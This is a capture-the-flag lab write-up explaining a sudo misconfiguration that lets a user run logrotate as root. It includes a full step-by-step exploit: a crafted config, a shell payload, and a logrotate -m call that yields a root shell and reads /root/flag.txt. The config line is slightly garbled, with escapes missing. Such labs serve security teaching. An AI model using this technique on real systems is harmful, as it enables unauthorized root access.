# Logrotate Privilege Escalation

**Category:** Linux  
**Port:** 22

## Objective

Retrieve the flag located in the system.

## Vulnerability

### Source — Sudo misconfiguration

The `challenge` user is allowed to run `logrotate` as root without restrictions:

```bash
sudo -l
```

```
(ALL) NOPASSWD: /usr/sbin/logrotate
```

### Misconfiguration — Arbitrary script execution

`logrotate` supports the `-m` option, which allows specifying a custom mail command.

This command is executed with elevated privileges.

### Impact — Privilege escalation

By controlling both:
- the logrotate configuration file
- the mail command

An attacker can execute arbitrary commands as root.

### Flag location

The flag is stored in:

```
/root/flag.txt
```

Only readable by root.

## Exploit

### Step 1 — Create malicious config

```bash
echo -e '/tmp/pwn {nmail attacker@attacker.comn}' > /tmp/pwn.config
```

### Step 2 — Create payload

```bash
echo '/bin/sh 0<&2 1>&2' > /tmp/pwn.sh
chmod +x /tmp/pwn.sh
```

### Step 3 — Trigger logrotate

```bash
sudo logrotate -m /tmp/pwn.sh -f /tmp/pwn.config
```

### Step 4 — Read the flag

```bash
cat /root/flag.txt
```

## Full Flow

```
Attacker                Target system
    |                        |
    |-- SSH challenge ------>|
    |                        |
    |-- sudo -l ------------>|
    |   find logrotate       |
    |                        |
    |-- create config ------>|
    |-- create payload ----->|
    |                        |
    |-- sudo logrotate ----->|
    |   root shell           |
    |                        |
    |-- read flag ---------->|
    |                        |
    |<------ FLAG -----------|
```

## Build & Run

```bash
docker build -t sudo-privesc .
docker run -p 22:22 sudo-privesc
```
